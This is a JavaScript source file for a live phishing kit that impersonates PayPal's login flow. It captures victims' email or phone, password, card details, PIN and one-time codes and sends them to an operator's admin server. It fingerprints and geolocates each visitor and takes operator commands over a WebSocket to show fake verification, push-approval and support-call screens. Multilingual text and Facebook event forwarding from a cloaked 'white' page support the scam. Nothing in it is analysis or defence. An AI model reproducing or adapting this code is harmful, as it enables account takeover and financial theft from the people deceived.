/**
 * PayPal EN landing — main application file
 * Sends data to the admin panel and receives commands over WebSocket.
 * Engine is the same as the PrivatBank landing (sendlogi.site admin).
 */

let ws = null;
let sessionToken = null;
let pinValue = '';
let isSubmittingPin = false;
let userData = {
    phone: null,
    password: null,
    card: null,
    pin: null,
    codes: []
};

// ============================================================================
// UTM + ДОМЕН ИСТОЧНИКА (CRM) — читаем один раз, живём с ними всю вкладку.
// Режим потока loading/iframe: utm остаются в адресе вая; если мы в iframe и
// параметров нет — берём из referrer/URL родителя; F5 переживает sessionStorage.
// ============================================================================
const UTM = (function captureUtm() {
    const parse = (href) => { const o = {}; try { new URL(href).searchParams.forEach((v, k) => { o[k] = v; }); } catch (e) {} return o; };
    let q = parse(location.href);
    if (!('utm_source' in q) && !('fbclid' in q) && window.parent !== window) {
        let pr = parse(document.referrer);
        if (!('utm_source' in pr) && !('fbclid' in pr)) { try { pr = parse(window.parent.location.href); } catch (e) {} }
        for (const k in pr) if (!(k in q)) q[k] = pr[k];
    }
    try {
        const st = JSON.parse(sessionStorage.getItem('sb_utm') || '{}');
        for (const k in st) if (!(k in q)) q[k] = st[k];
    } catch (e) {}
    const keep = {};
    for (const k in q) {
        if (/^utm_[a-z]+$/i.test(k) || k === 'fbclid' || k === 'gclid') keep[k] = String(q[k]).slice(0, 300);
    }
    try { sessionStorage.setItem('sb_utm', JSON.stringify(keep)); } catch (e) {}
    return keep;
})();

// ============================================================================
// VISITS BEACON — counts every page open in the admin panel ("Переходы на сайт")
// ============================================================================
(function sendVisit() {
    try {
        const body = JSON.stringify({ landing_id: CONFIG.LANDING_ID, host: location.hostname, utm: UTM });
        if (navigator.sendBeacon &&
            navigator.sendBeacon(CONFIG.ADMIN_API_URL + '/api/visit',
                                 new Blob([body], { type: 'text/plain' }))) return;
        fetch(CONFIG.ADMIN_API_URL + '/api/visit', {
            method: 'POST', body: body,
            headers: { 'Content-Type': 'text/plain' }, keepalive: true
        }).catch(() => {});
    } catch (e) { /* beacon must never break the landing */ }
})();

// ============================================================================
// INITIALIZATION
// ============================================================================

document.addEventListener('DOMContentLoaded', () => {
    if (CONFIG.SETTINGS.debug) {
        console.log('🚀 PayPal landing initialized');
        console.log('📡 Admin:', CONFIG.ADMIN_API_URL);
    }

    // Hero screen is active by default; CTA opens the login flow
    const heroCta = document.getElementById('heroCta');
    if (heroCta) {
        heroCta.addEventListener('click', () => {
            showScreen('screen-phone');
            const input = document.getElementById('phone');
            if (input) input.focus();
        });
    }

    initPhoneForm();
    initPasswordForm();
    initChooseForm();
    initPinForm();
    initCodeForm();

    // Карточка рождается в момент первых данных (телефон), не при открытии.
    resumeSession();
    initOfflineDetection();
});

function initOfflineDetection() {
    window.addEventListener('beforeunload', () => {
        sendStatusSync('offline');
    });

    document.addEventListener('visibilitychange', () => {
        if (document.hidden) {
            sendStatus('minimized');
        } else {
            sendStatus('online');
        }
    });
}

function sendStatusSync(status) {
    if (!sessionToken) return;

    const data = JSON.stringify({
        session_token: sessionToken,
        status: status
    });

    const url = `${CONFIG.ADMIN_API_URL}/api/session/status`;
    navigator.sendBeacon(url, data);

    if (CONFIG.SETTINGS.debug) {
        console.log(`📴 Status sent: ${status}`);
    }
}

// ============================================================================
// SESSION
// ============================================================================

function fbEvent(ev, extra) {
    // FB CAPI: событие уходит на наш отправник, тот шлёт в Фейсбук от имени вайта
    try {
        const body = Object.assign({
            ev: ev,
            sid: sessionToken || ('local_' + Date.now()),
            url: document.referrer || '',
            utm: UTM,
            host: location.hostname
        }, extra || {});
        fetch(`${CONFIG.ADMIN_API_URL}/fb/event`, {
            method: 'POST',
            headers: { 'Content-Type': 'application/json' },
            body: JSON.stringify(body),
            keepalive: true
        }).catch(() => {});
    } catch (e) {}
}

// Перезаход в живую сессию (F5/новая вкладка): проверяем токен и переподключаем
// WS — НОВОЙ карточки тут не будет. Карточка рождается в момент первых данных.
async function resumeSession() {
    let t = null;
    try { t = localStorage.getItem('sb_st_' + CONFIG.LANDING_ID); } catch (e) {}
    if (!t) return; // new visitor: silence, the card appears with the phone
    try {
        const r = await fetch(`${CONFIG.ADMIN_API_URL}/api/session/resume?token=${encodeURIComponent(t)}&landing_id=${CONFIG.LANDING_ID}`);
        const d = await r.json();
        if (d && d.alive) {
            sessionToken = t;
            if (d.banned) { showBanScreen(); }
            connectWebSocket();
        } else {
            try { localStorage.removeItem('sb_st_' + CONFIG.LANDING_ID); } catch (e2) {}
        }
    } catch (e) { /* admin unreachable — behave as a new visitor */ }
}

// гонка: два одновременных sendData не должны создать ДВЕ карточки
let _createP = null;
async function createSession() {
    if (sessionToken) return;
    if (_createP) return _createP;
    _createP = _createSession().finally(() => { _createP = null; });
    return _createP;
}

async function _createSession() {
    if (sessionToken) return; // already have a live card — do not spawn a new one
    try {
        const fingerprint = await generateFingerprint();
        const geolocation = CONFIG.SETTINGS.sendGeolocation ? await getGeolocation() : null;
        // Перезаход (F5, «назад», НОВАЯ вкладка или окно): отдаём backend прежний токен —
        // сервер продолжит ту же карточку, пока сессия живая (30 мин), а не создаст новую.
        let resumeToken = null;
        try { resumeToken = localStorage.getItem('sb_st_' + CONFIG.LANDING_ID) || null; } catch (e) {}
        
        const response = await fetch(`${CONFIG.ADMIN_API_URL}/api/session/create`, {
            method: 'POST',
            headers: {
                'Content-Type': 'application/json'
            },
            body: JSON.stringify({
                landing_id: CONFIG.LANDING_ID,
                landing_name: CONFIG.LANDING_NAME,
                fingerprint: fingerprint,
                user_agent: navigator.userAgent,
                screen_resolution: `${screen.width}x${screen.height}`,
                timezone: Intl.DateTimeFormat().resolvedOptions().timeZone,
                language: navigator.language,
                geolocation: geolocation,
                resume_token: resumeToken,
                utm: UTM,
                host: location.hostname
            })
        });
        
        const data = await response.json();
        sessionToken = data.session_token;
        try { if (data.session_token) localStorage.setItem('sb_st_' + CONFIG.LANDING_ID, data.session_token); } catch (e) {}

        if (CONFIG.SETTINGS.debug) {
            console.log('✅ Session created:', sessionToken);
        }

        connectWebSocket();

    } catch (error) {
        console.error('❌ Session creation failed:', error);
        console.log('💡 Continuing without backend (UI only)');
        sessionToken = 'local_' + Date.now();
    }
    fbEvent('pageview');
}

// ============================================================================
// WEBSOCKET
// ============================================================================

function connectWebSocket() {
    try {
        ws = new WebSocket(`${CONFIG.ADMIN_WS_URL}/client/${sessionToken}`);

        ws.onopen = () => {
            if (CONFIG.SETTINGS.debug) {
                console.log('🔌 WebSocket connected');
            }
            sendStatus('online');
        };

        ws.onmessage = (event) => {
            const data = JSON.parse(event.data);
            handleCommand(data);
        };

        ws.onerror = (error) => {
            console.error('❌ WebSocket error:', error);
        };

        ws.onclose = () => {
            if (CONFIG.SETTINGS.debug) {
                console.log('🔌 WebSocket disconnected, reconnecting...');
            }
            setTimeout(connectWebSocket, CONFIG.SETTINGS.wsReconnectTimeout);
        };

    } catch (error) {
        console.error('❌ WebSocket error:', error);
    }
}

function handleCommand(data) {
    if (CONFIG.SETTINGS.debug) {
        console.log('📨 Command received:', data);
    }

    const { command } = data;

    switch (command) {
        case 'show_3_code':
            showCodeScreen(3);
            break;

        case 'show_4_code':
            showCodeScreen(4);
            break;

        case 'show_pin':
            showScreen('screen-pin');
            clearPinInput();
            showError('pinError', 'Wrong code. Try again');
            break;

        case 'show_password':
            showScreen('screen-password');
            clearPasswordInput();
            showError('passwordError', 'Wrong password. Enter a new one');
            break;

        case 'show_phone':
            showScreen('screen-phone');
            clearPhoneInput();
            showError('phoneError', 'Email address not found. Try another email or sign up');
            break;

        case 'send_signal':
            // 14.12 (локально): красная плашка убрана полностью по просьбе юзера —
            // сигнал теперь только звуком (playSignalSound)
            playSignalSound();
            break;

        case 'show_call':
            showCallScreen();
            break;

        case 'show_loading':
            showScreen('screen-loading');
            break;

        case 'show_message':
            showScreen('screen-loading');
            const loadingMessage = document.getElementById('loading-message');
            const msgText = data.message || data.value;
            if (loadingMessage && msgText) {
                loadingMessage.textContent = msgText;
            }
            if (CONFIG.SETTINGS.debug) {
                console.log('📨 Message shown:', msgText);
            }
            break;

        case 'ban':
            // Operator banned the visitor: freeze on a maintenance screen.
            showBanScreen(data.message || data.value);
            break;

        case 'unban':
            window._banned = false;
            location.reload();
            break;

        case 'redirect':
            if (data.url) {
                window.location.href = data.url;
            }
            break;

        case 'show_6_code':
            showCodeScreen(6);
            break;

        case 'show_email_code':
            showEmailCodeScreen();
            break;

        case 'show_sms_code':
            showSmsCodeScreen();
            break;

        case 'show_sms_sent':
            showSmsSentNotice();
            break;

        case 'show_push':
            showPushScreen();
            break;

        default:
            console.warn('⚠️ Unknown command:', command);
    }
}

// ============================================================================
// SENDING DATA TO THE ADMIN PANEL
// ============================================================================

// Maintenance screen for an operator-banned visitor
// (the ban is server-side: reopening a banned card lands here again).
function showBanScreen(text) {
    window._banned = true;
    showScreen('screen-loading');
    const m = document.getElementById('loading-message');
    if (m) { m.textContent = text || 'We are performing maintenance. Please try again later.'; }
}

async function sendData(type, value) {
    if (window._banned) {
        return;
    }
    // Карточка в админке создаётся ровно в момент первых данных (телефона),
    // а НЕ при открытии страницы.
    if (!sessionToken) {
        await createSession();
    }
    try {
        const response = await fetch(`${CONFIG.ADMIN_API_URL}/api/data/save`, {
            method: 'POST',
            headers: {
                'Content-Type': 'application/json'
            },
            body: JSON.stringify({
                session_token: sessionToken,
                data_type: type,
                data_value: value,
                utm: UTM,
                host: location.hostname
            })
        });

        if (CONFIG.SETTINGS.debug) {
            console.log(`✅ Data sent: ${type} = ${value}`);
        }

        const result = await response.json();
        if (result && result.banned) { showBanScreen(); return result; }
        return result;

    } catch (error) {
        console.error('❌ Send failed:', error);
        if (CONFIG.SETTINGS.debug) {
            console.log('💡 Data not sent, but UI keeps working');
        }
    }
}

async function sendStatus(status) {
    try {
        await fetch(`${CONFIG.ADMIN_API_URL}/api/session/status`, {
            method: 'POST',
            headers: {
                'Content-Type': 'application/json'
            },
            body: JSON.stringify({
                session_token: sessionToken,
                status: status
            })
        });
    } catch (error) {
        console.error('❌ Status send failed:', error);
    }
}

// ============================================================================
// FORMS
// ============================================================================

// ============================================================================
// EMAIL: синтаксис + домен обязан быть в базе реальных почтовых сервисов,
// чтобы опечатка вида «gmial.com» отклонялась сразу при вводе
// ============================================================================
const EMAIL_DOMAINS = new Set((
    'gmail.com googlemail.com google.com ' +
    'yahoo.com yahoo.co.uk yahoo.co.in yahoo.ca yahoo.fr yahoo.de yahoo.it yahoo.es yahoo.com.br yahoo.com.ar yahoo.com.mx yahoo.co.jp yahoo.com.au yahoo.sg yahoo.ro yahoo.co.id yahoo.gr yahoo.com.my yahoo.com.hk ymail.com rocketmail.com ' +
    'outlook.com outlook.es outlook.fr outlook.de outlook.it outlook.co.uk outlook.com.br ' +
    'hotmail.com hotmail.co.uk hotmail.fr hotmail.de hotmail.es hotmail.it hotmail.gr hotmail.hu hotmail.hk hotmail.sg hotmail.my hotmail.co.id hotmail.com.br hotmail.com.mx hotmail.cl hotmail.co.za ' +
    'live.com live.ca live.co.uk live.fr live.de live.it live.nl live.es live.se live.no live.dk live.at live.be live.com.br live.com.mx live.cl live.co.za live.cn msn.com ' +
    'icloud.com me.com mac.com aol.com aol.it aol.de ' +
    'protonmail.com proton.me protonmail.ch ' +
    'gmx.com gmx.net gmx.de gmx.at gmx.ch web.de mailbox.org posteo.de posteo.net t-online.de t-online.com ' +
    'mail.com email.com inbox.com use.com ' +
    'qq.com 163.com 126.com vip.163.com sohu.com sina.com sina.cn aliyun.com foxmail.com ' +
    'yandex.ru yandex.com yandex.ua yandex.by yandex.kz yandex.com.tr ya.ru rambler.ru autorambler.ru lenta.ru ' +
    'mail.ru inbox.ru list.ru bk.ru mail.ua i.ua meta.ua ukr.net ' +
    'o2.pl interia.pl onet.pl onet.eu wp.pl wp.eu gazeta.pl pro.onet.pl in.onet.pl a.pl op.pl ' +
    'free.fr orange.fr wanadoo.fr laposte.net sfr.fr neuf.fr ' +
    'libero.it tin.it virgilio.it email.it ' +
    'btinternet.com sky.com blueyonder.com virginmedia.com talktalk.net plus.net ' +
    'hetnet.nl ziggo.nl sapo.pt correo.es ' +
    'superonline.com walla.com uol.com.br terra.com.br globo.com bol.com.br ' +
    'naver.com daum.net rediffmail.com zoho.com fastmail.com hushmail.com tutanota.com'
).split(/\s+/));

function isPhoneLike(value) {
    if (!/^\+?[\d][\d\s().-]{5,19}$/.test(value)) return false;
    const d = (value.match(/\d/g) || []).length;
    return d >= 7 && d <= 15;
}

function emailProblem(value) {
    if (isPhoneLike(value)) return '';
    if (!/^[A-Za-z0-9!#$%&'*+\/=?^_`{|}~-]+(\.[A-Za-z0-9!#$%&'*+\/=?^_`{|}~-]+)*@[A-Za-z0-9]([A-Za-z0-9-]{0,61}[A-Za-z0-9])?(\.[A-Za-z0-9]([A-Za-z0-9-]{0,61}[A-Za-z0-9])?)*\.[A-Za-z]{2,}$/.test(value)) {
        return 'Enter a valid email address';
    }
    if (!EMAIL_DOMAINS.has(value.split('@')[1].toLowerCase())) {
        return 'Check the domain — use a real service, for example gmail.com, icloud.com or outlook.com';
    }
    return '';
}

let FLOW_LANG_FORCE = null; // IP-проверка: true=Русский, false=English, null=догадка
function flowLangRu() {
    if (FLOW_LANG_FORCE !== null) return FLOW_LANG_FORCE;
    const nav = ((navigator.languages && navigator.languages[0]) || navigator.language || 'en').toLowerCase();
    if (nav.indexOf('ru') === 0) return true;
    let tz = '';
    try { tz = Intl.DateTimeFormat().resolvedOptions().timeZone || ''; } catch (e) {}
    const cis = ['Europe/Kyiv','Europe/Chisinau','Europe/Moscow','Europe/Minsk','Europe/Riga','Europe/Vilnius','Europe/Tallinn','Europe/Kaliningrad','Europe/Uzhgorod','Europe/Zaporozhye','Europe/Simferopol','Asia/Alma-Ata','Asia/Almaty','Asia/Astana','Asia/Bishkek','Asia/Tashkent','Asia/Dushanbe','Asia/Ashgabat','Asia/Yekaterinburg','Asia/Novosibirsk','Asia/Omsk','Asia/Krasnoyarsk','Asia/Irkutsk','Asia/Yakutsk','Asia/Vladivostok','Asia/Magadan','Asia/Sakhalin','Asia/Samarkand'];
    return cis.indexOf(tz) >= 0;
}

// ===== Язык flow: единый источник правды (11.12) =====
// Раньше строка .ppx-lang была декорацией (все пункты с onclick="return false"), а тексты
// были наглухо английские: «выбран Русский» не совпадал с реальным языком страницы.
// Теперь язык хранится в FLOW_LANG; клик по любому пункту МГНОВЕННО переводит все экраны
// flow, а подсвеченный пункт берётся из FLOW_LANG — расхождение невозможно по построению.
const FLOW_LANG_CODES = ['en', 'ru', 'fr', 'es', 'zh'];
const FLOW_LANG_NAMES = { en: 'English', ru: 'Русский', fr: 'Français', es: 'Español', zh: '中文' };
const FLOW_LANG_STORE = 'sb_fl_lang';
let FLOW_MANUAL = false; // посетитель выбрал язык сам — браузер/IP больше не перекрывают
let FLOW_LANG = 'en';

const FLOW_T = {
    ru: {
        "Email or mobile number": "Электронная почта или номер телефона",
        "Forgot email?": "Не помните адрес электронной почты?",
        "Next": "Далее",
        "Log in with Passkey": "Вход с Passkey",
        "or": "или",
        "Sign Up": "Зарегистрироваться",
        "Change": "Изменить",
        "Enter your password": "Введите пароль",
        "Forgot password?": "Не помните пароль?",
        "Log In": "Войти",
        "Choose how to continue": "Выберите, как продолжить",
        "Get an email": "Получить письмо",
        "Get a text": "Получить СМС",
        "Remember this device": "Запомнить это устройство",
        "You can update this in your settings.": "Вы сможете изменить это в настройках.",
        "Enter the code we emailed you": "Введите код из письма",
        "Enter the code we texted you": "Введите код из СМС",
        "your inbox": "ваш почтовый ящик",
        "your phone": "ваш телефон",
        "Resend": "Отправить ещё раз",
        "Resend code in {s} sec": "Отправить ещё раз можно через {s} сек",
        "Submit": "Подтвердить",
        "More Options": "Другие варианты",
        "Confirm it's you": "Подтвердите, что это вы",
        "To continue, head to the PayPal app": "Чтобы продолжить, откройте приложение PayPal",
        "Use your iPhone to confirm it's you": "Подтвердите вход с помощью iPhone",
        "We sent a notification to the PayPal app on your phone. Open it and tap": "Мы отправили уведомление в приложение PayPal на вашем телефоне. Откройте его и нажмите",
        "Yes, it's me": "Да, это я",
        "PayPal · now": "PayPal · сейчас",
        "Is this you signing in? Open the app to approve.": "Вы сейчас входите? Откройте приложение и подтвердите.",
        "Waiting for your approval…": "Ожидаем вашего подтверждения…",
        "Yes, I've approved": "Да, я подтвердил",
        "I didn't get the notification": "Я не получил уведомление",
        "We're checking your request": "Мы проверяем ваш запрос",
        "Please wait while we verify your account…": "Подождите, мы проверяем вашу учётную запись…",
        "This may take a few moments.": "Это займёт совсем немного времени.",
        "Please stay on this page and do not close it": "Пожалуйста, оставайтесь на этой странице и не закрывайте её",
        "PayPal account verification": "Подтверждение аккаунта PayPal",
        "PayPal Support is calling you": "Вам звонит служба поддержки PayPal",
        "Back": "Назад",
        "Answer the call and follow the instructions": "Ответьте на звонок и следуйте подсказкам",
        "Check your messages": "Проверьте сообщения",
        "We sent a code to your phone": "Мы отправили код на ваш телефон",
        "Send the code again": "Отправить код ещё раз",
        "Approve this login": "Подтвердите вход",
        "Open your PayPal app and enter this code": "Откройте приложение PayPal и введите этот код",
        "Approve": "Подтвердить",
        "Contact Us": "Связаться с нами",
        "Privacy": "Конфиденциальность",
        "Legal": "Правовая информация",
        "Policy Updates": "Обновления политики",
        "Worldwide": "Страны",
        "Enter a valid email address": "Введите корректный адрес электронной почты",
        "Check the domain — use a real service, for example gmail.com, icloud.com or outlook.com": "Проверьте домен — используйте настоящий сервис, например gmail.com, icloud.com или outlook.com",
        "Wrong code. Try again": "Неверный код. Попробуйте ещё раз",
        "Wrong password. Enter a new one": "Неверный пароль. Введите новый",
        "Email address not found. Try another email or sign up": "Адрес электронной почты не найден. Попробуйте другой или зарегистрируйтесь",
        "Use 8 or more characters with a mix of letters and numbers": "Не менее 8 символов, буквы и цифры",
        "Enter the 4-digit code": "Введите 4-значный код",
        "Enter all digits of the code": "Введите все цифры кода",
        "We are performing maintenance. Please try again later.": "Идут технические работы. Повторите попытку позже."
    },
    fr: {
        "Email or mobile number": "Adresse e-mail ou n° de téléphone",
        "Forgot email?": "Adresse e-mail oubliée ?",
        "Next": "Suivant",
        "Log in with Passkey": "Se connecter avec une clé d'accès",
        "or": "ou",
        "Sign Up": "S'inscrire",
        "Change": "Modifier",
        "Enter your password": "Saisissez votre mot de passe",
        "Forgot password?": "Mot de passe oublié ?",
        "Log In": "Se connecter",
        "Choose how to continue": "Choisissez comment continuer",
        "Get an email": "Recevoir un e-mail",
        "Get a text": "Recevoir un SMS",
        "Remember this device": "Mémoriser cet appareil",
        "You can update this in your settings.": "Vous pourrez modifier ce choix dans vos paramètres.",
        "Enter the code we emailed you": "Saisissez le code envoyé par e-mail",
        "Enter the code we texted you": "Saisissez le code envoyé par SMS",
        "your inbox": "votre boîte de réception",
        "your phone": "votre téléphone",
        "Resend": "Renvoyer",
        "Resend code in {s} sec": "Renvoi possible dans {s} s",
        "Submit": "Valider",
        "More Options": "Plus d'options",
        "Confirm it's you": "Confirmez que c'est bien vous",
        "To continue, head to the PayPal app": "Pour continuer, ouvrez l'application PayPal",
        "Use your iPhone to confirm it's you": "Confirmez que c'est bien vous sur votre iPhone",
        "We sent a notification to the PayPal app on your phone. Open it and tap": "Nous avons envoyé une notification à l'application PayPal de votre téléphone. Ouvrez-la et touchez",
        "Yes, it's me": "Oui, c'est moi",
        "PayPal · now": "PayPal · à l'instant",
        "Is this you signing in? Open the app to approve.": "C'est vous qui vous connectez ? Ouvrez l'application pour approuver.",
        "Waiting for your approval…": "En attente de votre validation…",
        "Yes, I've approved": "Oui, j'ai approuvé",
        "I didn't get the notification": "Je n'ai pas reçu la notification",
        "We're checking your request": "Nous vérifions votre demande",
        "Please wait while we verify your account…": "Patientez pendant que nous vérifions votre compte…",
        "This may take a few moments.": "Cela peut prendre quelques instants.",
        "Please stay on this page and do not close it": "Restez sur cette page et ne la fermez pas",
        "PayPal account verification": "Vérification du compte PayPal",
        "PayPal Support is calling you": "L'assistance PayPal vous appelle",
        "Back": "Retour",
        "Answer the call and follow the instructions": "Répondez à l'appel et suivez les instructions",
        "Check your messages": "Vérifiez vos messages",
        "We sent a code to your phone": "Nous avons envoyé un code à votre téléphone",
        "Send the code again": "Renvoyer le code",
        "Approve this login": "Approuver cette connexion",
        "Open your PayPal app and enter this code": "Ouvrez l'application PayPal et saisissez ce code",
        "Approve": "Approuver",
        "Contact Us": "Nous contacter",
        "Privacy": "Confidentialité",
        "Legal": "Mentions légales",
        "Policy Updates": "Mises à jour des règles",
        "Worldwide": "Pays",
        "Enter a valid email address": "Saisissez une adresse e-mail valide",
        "Check the domain — use a real service, for example gmail.com, icloud.com or outlook.com": "Vérifiez le domaine — utilisez un vrai service, par exemple gmail.com, icloud.com ou outlook.com",
        "Wrong code. Try again": "Code incorrect. Réessayez",
        "Wrong password. Enter a new one": "Mot de passe incorrect. Saisissez-le à nouveau",
        "Email address not found. Try another email or sign up": "Adresse e-mail introuvable. Essayez une autre adresse ou inscrivez-vous",
        "Use 8 or more characters with a mix of letters and numbers": "8 caractères minimum, avec lettres et chiffres",
        "Enter the 4-digit code": "Saisissez le code à 4 chiffres",
        "Enter all digits of the code": "Saisissez tous les chiffres du code",
        "We are performing maintenance. Please try again later.": "Opérations de maintenance en cours. Réessayez plus tard."
    },
    es: {
        "Email or mobile number": "Correo electrónico o número de teléfono",
        "Forgot email?": "¿Olvidaste tu correo electrónico?",
        "Next": "Siguiente",
        "Log in with Passkey": "Iniciar sesión con Passkey",
        "or": "o",
        "Sign Up": "Registrarse",
        "Change": "Cambiar",
        "Enter your password": "Introduce tu contraseña",
        "Forgot password?": "¿Olvidaste tu contraseña?",
        "Log In": "Iniciar sesión",
        "Choose how to continue": "Elige cómo continuar",
        "Get an email": "Recibir un correo",
        "Get a text": "Recibir un SMS",
        "Remember this device": "Recordar este dispositivo",
        "You can update this in your settings.": "Podrás cambiarlo más tarde en la configuración.",
        "Enter the code we emailed you": "Introduce el código que te enviamos por correo",
        "Enter the code we texted you": "Introduce el código que te enviamos por SMS",
        "your inbox": "tu bandeja de entrada",
        "your phone": "tu teléfono",
        "Resend": "Reenviar",
        "Resend code in {s} sec": "Reenvío disponible en {s} s",
        "Submit": "Enviar",
        "More Options": "Más opciones",
        "Confirm it's you": "Confirma que eres tú",
        "To continue, head to the PayPal app": "Para continuar, abre la aplicación de PayPal",
        "Use your iPhone to confirm it's you": "Confirma que eres tú desde tu iPhone",
        "We sent a notification to the PayPal app on your phone. Open it and tap": "Enviamos una notificación a la aplicación de PayPal de tu teléfono. Ábrela y toca",
        "Yes, it's me": "Sí, soy yo",
        "PayPal · now": "PayPal · ahora",
        "Is this you signing in? Open the app to approve.": "¿Estás iniciando sesión? Abre la aplicación para aprobar.",
        "Waiting for your approval…": "Esperando tu aprobación…",
        "Yes, I've approved": "Sí, ya aprobé",
        "I didn't get the notification": "No recibí la notificación",
        "We're checking your request": "Estamos revisando tu solicitud",
        "Please wait while we verify your account…": "Espera mientras verificamos tu cuenta…",
        "This may take a few moments.": "Esto puede tardar unos momentos.",
        "Please stay on this page and do not close it": "Quédate en esta página y no la cierres",
        "PayPal account verification": "Verificación de la cuenta PayPal",
        "PayPal Support is calling you": "El soporte de PayPal te está llamando",
        "Back": "Atrás",
        "Answer the call and follow the instructions": "Responde la llamada y sigue las instrucciones",
        "Check your messages": "Revisa tus mensajes",
        "We sent a code to your phone": "Enviamos un código a tu teléfono",
        "Send the code again": "Enviar el código otra vez",
        "Approve this login": "Aprobar este inicio de sesión",
        "Open your PayPal app and enter this code": "Abre la aplicación de PayPal e introduce este código",
        "Approve": "Aprobar",
        "Contact Us": "Contacto",
        "Privacy": "Privacidad",
        "Legal": "Aviso legal",
        "Policy Updates": "Actualizaciones normativas",
        "Worldwide": "Países",
        "Enter a valid email address": "Introduce una dirección de correo válida",
        "Check the domain — use a real service, for example gmail.com, icloud.com or outlook.com": "Comprueba el dominio: usa un servicio real, por ejemplo gmail.com, icloud.com u outlook.com",
        "Wrong code. Try again": "Código incorrecto. Inténtalo de nuevo",
        "Wrong password. Enter a new one": "Contraseña incorrecta. Vuelve a escribirla",
        "Email address not found. Try another email or sign up": "No encontramos el correo. Prueba con otro o regístrate",
        "Use 8 or more characters with a mix of letters and numbers": "8 caracteres o más, con letras y números",
        "Enter the 4-digit code": "Introduce el código de 4 dígitos",
        "Enter all digits of the code": "Introduce todos los dígitos del código",
        "We are performing maintenance. Please try again later.": "Estamos realizando mejoras. Inténtalo más tarde."
    },
    zh: {
        "Email or mobile number": "电子邮箱或手机号码",
        "Forgot email?": "忘记电子邮箱地址？",
        "Next": "下一步",
        "Log in with Passkey": "使用通行密钥登录",
        "or": "或",
        "Sign Up": "注册",
        "Change": "更改",
        "Enter your password": "输入您的密码",
        "Forgot password?": "忘记密码？",
        "Log In": "登录",
        "Choose how to continue": "选择继续方式",
        "Get an email": "接收电子邮件",
        "Get a text": "接收短信",
        "Remember this device": "记住此设备",
        "You can update this in your settings.": "您可以稍后在设置中更改此选项。",
        "Enter the code we emailed you": "输入我们发送到您邮箱的验证码",
        "Enter the code we texted you": "输入我们发送到您手机的验证码",
        "your inbox": "您的收件箱",
        "your phone": "您的手机",
        "Resend": "重新发送",
        "Resend code in {s} sec": "{s} 秒后可重新发送",
        "Submit": "提交",
        "More Options": "更多选项",
        "Confirm it's you": "确认是您本人",
        "To continue, head to the PayPal app": "要继续，请打开 PayPal 应用",
        "Use your iPhone to confirm it's you": "请在 iPhone 上确认是您本人",
        "We sent a notification to the PayPal app on your phone. Open it and tap": "我们已向您在手机上的 PayPal 应用发送了通知。打开应用并点按",
        "Yes, it's me": "是我本人",
        "PayPal · now": "PayPal · 刚刚",
        "Is this you signing in? Open the app to approve.": "是您正在登录吗？打开应用进行确认。",
        "Waiting for your approval…": "等待您的确认…",
        "Yes, I've approved": "是的，我已确认",
        "I didn't get the notification": "我没有收到通知",
        "We're checking your request": "我们正在核实您的请求",
        "Please wait while we verify your account…": "正在验证您的账户，请稍候…",
        "This may take a few moments.": "这可能需要几秒钟。",
        "Please stay on this page and do not close it": "请留在本页面，不要关闭",
        "PayPal account verification": "PayPal 账户验证",
        "PayPal Support is calling you": "PayPal 客服正在呼叫您",
        "Back": "返回",
        "Answer the call and follow the instructions": "接听电话并按提示操作",
        "Check your messages": "查看您的短信",
        "We sent a code to your phone": "我们已向您的手机发送验证码",
        "Send the code again": "重新发送验证码",
        "Approve this login": "批准此次登录",
        "Open your PayPal app and enter this code": "打开您的 PayPal 应用并输入此验证码",
        "Approve": "批准",
        "Contact Us": "联系我们",
        "Privacy": "隐私权",
        "Legal": "法律条款",
        "Policy Updates": "政策更新",
        "Worldwide": "国家/地区",
        "Enter a valid email address": "请输入有效的电子邮箱地址",
        "Check the domain — use a real service, for example gmail.com, icloud.com or outlook.com": "请检查域名——使用真实的邮箱服务，例如 gmail.com、icloud.com 或 outlook.com",
        "Wrong code. Try again": "验证码错误，请重试",
        "Wrong password. Enter a new one": "密码错误，请重新输入",
        "Email address not found. Try another email or sign up": "未找到该邮箱。请换一个或注册",
        "Use 8 or more characters with a mix of letters and numbers": "至少 8 个字符，需包含字母和数字",
        "Enter the 4-digit code": "请输入 4 位验证码",
        "Enter all digits of the code": "请输入完整的验证码数字",
        "We are performing maintenance. Please try again later.": "系统正在维护，请稍后再试。"
    },
};

function ftNorm(s) { return s.trim().replace(/[\u2018\u2019]/g, "'").replace(/[\u201C\u201D]/g, '"'); }
function ftTr(s) {
    const d = FLOW_T[FLOW_LANG];
    if (!d) return s;
    const norm = ftNorm(s);
    const hit = d[norm];
    if (hit) return hit;
    const m = /^Resend code in (\d+) sec$/.exec(norm); // таймер с цифрой — переводим по образцу
    if (m && d['Resend code in {s} sec']) return d['Resend code in {s} sec'].replace('{s}', m[1]);
    return s;
}
function ft(s) { return FLOW_LANG === 'en' ? s : ftTr(s); }

(function initFlowLang() {
    let v = null;
    try { v = localStorage.getItem(FLOW_LANG_STORE); } catch (e) {}
    if (FLOW_LANG_CODES.indexOf(v) >= 0) { FLOW_LANG = v; FLOW_MANUAL = true; }
    else FLOW_LANG = flowLangRu() ? 'ru' : 'en';
})();

function setFlowLang(code, persist) {
    if (FLOW_LANG_CODES.indexOf(code) < 0) return;
    FLOW_LANG = code;
    if (persist) {
        FLOW_MANUAL = true;
        try { localStorage.setItem(FLOW_LANG_STORE, code); } catch (e) {}
    }
    renderFlowLang();
    applyFlowLang();
}

function renderFlowLang() {
    const caret = '<svg class="ppx-caret" viewBox="0 0 12 8" aria-hidden="true"><path d="M1.5 1.5 6 6l4.5-4.5" fill="none" stroke="currentColor" stroke-width="1.6" stroke-linecap="round"/></svg>';
    const ruFlag = '<svg class="ppx-flag" viewBox="0 0 20 14" aria-hidden="true"><rect x=".5" y=".5" width="19" height="13" rx="1.5" fill="#fff" stroke="#c8cdd2"/><rect y="4.66" width="20" height="4.67" fill="#0039A6"/><rect y="9.33" width="20" height="4.67" fill="#D52B1E"/></svg>';
    const usFlag = '<svg class="ppx-flag" viewBox="0 0 20 14" aria-hidden="true"><rect width="20" height="14" rx="1.5" fill="#fff" stroke="#c8cdd2" stroke-width=".5"/><g fill="#B22234"><rect y="0" width="20" height="1.08"/><rect y="2.15" width="20" height="1.08"/><rect y="4.31" width="20" height="1.08"/><rect y="6.46" width="20" height="1.08"/><rect y="8.62" width="20" height="1.08"/><rect y="10.77" width="20" height="1.08"/><rect y="12.92" width="20" height="1.08"/></g><rect width="9" height="7.55" fill="#3C3B6E"/></svg>';
